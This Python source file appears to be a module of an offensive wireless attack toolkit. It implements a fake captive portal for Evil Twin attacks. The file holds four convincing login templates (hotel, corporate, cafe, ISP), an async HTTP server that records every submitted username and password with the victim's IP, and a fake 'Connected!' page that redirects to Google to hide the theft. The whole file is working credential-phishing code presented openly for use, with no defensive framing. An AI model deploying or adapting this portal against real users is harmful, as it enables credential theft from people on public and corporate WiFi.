"""
Captive Portal — fake login page that captures cleartext credentials.

Serves a convincing WiFi/hotel/corporate login page on HTTP port 80.
When combined with:
  - Rogue DHCP  → make us the gateway + DNS server
  - DNS spoofing → redirect all HTTP to our IP
  - iptables    → redirect port 80 to our portal port

Victims see a login form and submit credentials we capture.
Works best as part of an Evil Twin AP attack.
"""

from __future__ import annotations

import asyncio
import html
import json
import time
import urllib.parse
from pathlib import Path
from typing import List, Optional, Dict, TYPE_CHECKING

from rich.console import Console
from rich.table import Table
from rich import box

if TYPE_CHECKING:
    from core.session import Session

console = Console()


# ── Portal HTML templates ──────────────────────────────────────────────────

_PORTAL_STYLES = """
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body {
    font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Arial, sans-serif;
    background: linear-gradient(135deg, #1a1a2e, #16213e, #0f3460);
    min-height: 100vh;
    display: flex;
    align-items: center;
    justify-content: center;
  }
  .card {
    background: rgba(255,255,255,0.97);
    border-radius: 12px;
    padding: 40px;
    width: 380px;
    box-shadow: 0 20px 60px rgba(0,0,0,0.4);
  }
  .logo { text-align: center; margin-bottom: 24px; }
  .logo img { max-width: 120px; height: auto; }
  .logo h2 { color: #1a1a2e; font-size: 1.4rem; margin-top: 8px; }
  .logo p  { color: #666; font-size: 0.85rem; margin-top: 4px; }
  label    { display: block; margin-bottom: 6px; font-size: 0.85rem; color: #444; font-weight: 600; }
  input    {
    width: 100%; padding: 12px 14px; border: 1.5px solid #ddd;
    border-radius: 8px; font-size: 0.95rem; transition: border-color .2s;
    margin-bottom: 16px; background: #fafafa;
  }
  input:focus { outline: none; border-color: #0f3460; background: #fff; }
  button {
    width: 100%; padding: 13px; background: #0f3460; color: #fff;
    border: none; border-radius: 8px; font-size: 1rem; font-weight: 600;
    cursor: pointer; transition: background .2s;
  }
  button:hover { background: #16213e; }
  .footer { text-align: center; margin-top: 16px; color: #999; font-size: 0.75rem; }
  .spinner { display: none; text-align: center; padding: 20px; }
</style>
"""

_PORTAL_TEMPLATES: Dict[str, str] = {
    "hotel": """<!DOCTYPE html><html><head><meta charset="utf-8">
<title>Hotel WiFi — Guest Login</title>{styles}</head><body>
<div class="card">
  <div class="logo">
    <h2>🏨 Hotel WiFi Access</h2>
    <p>Sign in with your room credentials</p>
  </div>
  <form method="POST" action="/login">
    <label>Room Number</label>
    <input type="text" name="username" placeholder="e.g. 214" required autofocus>
    <label>Last Name / Password</label>
    <input type="password" name="password" placeholder="Your surname" required>
    <button type="submit">Connect to Internet</button>
  </form>
  <p class="footer">© Grand Hotel &bull; Secure WiFi</p>
</div></body></html>""",

    "corporate": """<!DOCTYPE html><html><head><meta charset="utf-8">
<title>Corporate WiFi — Sign In</title>{styles}</head><body>
<div class="card">
  <div class="logo">
    <h2>🏢 Corporate Network</h2>
    <p>Please authenticate to access the network</p>
  </div>
  <form method="POST" action="/login">
    <label>Username (domain\\user)</label>
    <input type="text" name="username" placeholder="CORP\\username" required autofocus>
    <label>Password</label>
    <input type="password" name="password" required>
    <button type="submit">Sign In</button>
  </form>
  <p class="footer">IT Department &bull; Unauthorized access prohibited</p>
</div></body></html>""",

    "cafe": """<!DOCTYPE html><html><head><meta charset="utf-8">
<title>Free WiFi — Guest Access</title>{styles}</head><body>
<div class="card">
  <div class="logo">
    <h2>☕ Free WiFi</h2>
    <p>Sign in with email to continue</p>
  </div>
  <form method="POST" action="/login">
    <label>Email Address</label>
    <input type="email" name="username" placeholder="you@example.com" required autofocus>
    <label>Password</label>
    <input type="password" name="password" placeholder="WiFi password (on receipt)" required>
    <button type="submit">Get Connected</button>
  </form>
  <p class="footer">By connecting you agree to our Terms of Service</p>
</div></body></html>""",

    "isp": """<!DOCTYPE html><html><head><meta charset="utf-8">
<title>Internet Access — Login</title>{styles}</head><body>
<div class="card">
  <div class="logo">
    <h2>🌐 Internet Access</h2>
    <p>Please log in to continue</p>
  </div>
  <form method="POST" action="/login">
    <label>Username</label>
    <input type="text" name="username" required autofocus>
    <label>Password</label>
    <input type="password" name="password" required>
    <button type="submit">Login</button>
  </form>
  <p class="footer">Powered by Network Services</p>
</div></body></html>""",
}

_REDIRECT_PAGE = """<!DOCTYPE html><html><head><meta charset="utf-8">
<meta http-equiv="refresh" content="3;url=http://www.google.com">
{styles}</head><body>
<div class="card" style="text-align:center;">
  <h2 style="color:#0f3460;">✓ Connected!</h2>
  <p style="margin-top:16px;color:#666;">You are now connected to the internet.</p>
  <p style="margin-top:8px;color:#999;font-size:0.85rem;">Redirecting in 3 seconds...</p>
</div></body></html>"""


class CaptivePortal:
    """
    Async HTTP captive portal server.

    Listens on a configurable port (default 8080, redirect from 80 via iptables).
    All requests → portal page. POST /login → capture credentials → redirect.

    Features:
    - 4 portal templates (hotel, corporate, cafe, isp)
    - Custom title/logo injection
    - Credential log + live console display
    - Integration with session.captured_creds
    - HTTPS redirect handling (302 → HTTP)
    """

    def __init__(self, session: "Session") -> None:
        self.session     = session
        self._stop_event = asyncio.Event()
        self.port: int   = 8080
        self.template: str = "hotel"
        self.redirect_url: str = "http://www.google.com"
        self._captures: List[dict] = []
        self._server: Optional[asyncio.AbstractServer] = None

    # ── Public API ─────────────────────────────────────────────────────────

    async def start(self) -> None:
        s = self.session
        if "captive_portal" not in s.attacks_run:
            s.attacks_run.append("captive_portal")

        console.print(f"\n  [bold green]Captive Portal[/bold green]")
        console.print(f"  Template:  [white]{self.template}[/white]")
        console.print(f"  Port:      [white]{self.port}[/white]")
        console.print(f"  Redirect → [white]{self.redirect_url}[/white]\n")

        self._server = await asyncio.start_server(
            self._handle_connection,
            host="0.0.0.0",
            port=self.port,
        )
        addrs = ", ".join(str(s.getsockname()) for s in self._server.sockets)
        console.print(f"  [green]✓ Portal server listening on {addrs}[/green]")
        console.print("  [dim]Waiting for victims...[/dim]\n")

        async with self._server:
            await self._stop_event.wait()

    async def stop(self) -> None:
        self._stop_event.set()
        if self._server:
            self._server.close()

    # ── HTTP Handler ───────────────────────────────────────────────────────

    async def _handle_connection(
        self,
        reader: asyncio.StreamReader,
        writer: asyncio.StreamWriter,
    ) -> None:
        try:
            peer = writer.get_extra_info("peername")
            client_ip = peer[0] if peer else "unknown"

            raw = await asyncio.wait_for(reader.read(8192), timeout=10)
            request = raw.decode(errors="replace")

            method, path, body = self._parse_request(request)

            if method == "GET":
                response = self._serve_portal(path)
            elif method == "POST" and "/login" in path:
                response = await self._handle_login(client_ip, body)
            else:
                response = self._redirect_to_portal()

            writer.write(response)
            await writer.drain()

        except Exception:
            pass
        finally:
            try:
                writer.close()
            except Exception:
                pass

    def _parse_request(self, raw: str):
        lines = raw.split("\r\n")
        method = path = ""
        body = ""
        if lines:
            parts = lines[0].split(" ")
            method = parts[0] if len(parts) > 0 else "GET"
            path   = parts[1] if len(parts) > 1 else "/"
        # Extract body (after blank line)
        if "\r\n\r\n" in raw:
            body = raw.split("\r\n\r\n", 1)[1]
        return method, path, body

    def _serve_portal(self, path: str) -> bytes:
        """Serve the portal HTML page."""
        tmpl = _PORTAL_TEMPLATES.get(self.template, _PORTAL_TEMPLATES["hotel"])
        body = tmpl.format(styles=_PORTAL_STYLES)
        return self._http_ok(body)

    async def _handle_login(self, client_ip: str, body: str) -> bytes:
        """Parse POST credentials and capture them."""
        params = urllib.parse.parse_qs(body)
        username = params.get("username", [""])[0]
        password = params.get("password", [""])[0]

        # Sanitise for display only; raw values stored
        u_safe = html.escape(username)
        p_safe = html.escape(password)

        capture = {
            "client_ip": client_ip,
            "username": username,
            "password": password,
            "timestamp": time.time(),
            "template": self.template,
        }
        self._captures.append(capture)

        # Store in main session as a credential
        from core.session import CapturedCredential
        cred = CapturedCredential(
            protocol="CAPTIVE_PORTAL",
            url=f"portal/{self.template}",
            username=username,
            password=password,
            source_ip=client_ip,
        )
        self.session.add_credential(cred)
        self.session.stats.portal_captures += 1

        console.print(
            f"  [bold red][PORTAL][/bold red] {client_ip} → "
            f"user=[yellow]{u_safe}[/yellow] pass=[red]{p_safe}[/red]"
        )

        # Serve the success + redirect page
        page = _REDIRECT_PAGE.format(styles=_PORTAL_STYLES)
        return self._http_ok(page)

    def _redirect_to_portal(self) -> bytes:
        """302 redirect to /login for any unrecognised path."""
        return (
            b"HTTP/1.1 302 Found\r\n"
            b"Location: /\r\n"
            b"Content-Length: 0\r\n"
            b"Connection: close\r\n\r\n"
        )

    @staticmethod
    def _http_ok(body: str) -> bytes:
        encoded = body.encode()
        header = (
            f"HTTP/1.1 200 OK\r\n"
            f"Content-Type: text/html; charset=utf-8\r\n"
            f"Content-Length: {len(encoded)}\r\n"
            f"Connection: close\r\n\r\n"
        )
        return header.encode() + encoded

    # ── Summary ────────────────────────────────────────────────────────────

    def print_captures(self) -> None:
        if not self._captures:
            console.print("  [dim]No credentials captured via portal.[/dim]")
            return
        t = Table(title=f"Portal Captures ({len(self._captures)})", box=box.ROUNDED)
        t.add_column("Client IP",  style="cyan")
        t.add_column("Username",   style="yellow")
        t.add_column("Password",   style="red")
        t.add_column("Time",       style="dim")
        for c in self._captures:
            t.add_row(
                c["client_ip"],
                c["username"],
                c["password"],
                time.strftime("%H:%M:%S", time.localtime(c["timestamp"])),
            )
        console.print(t)
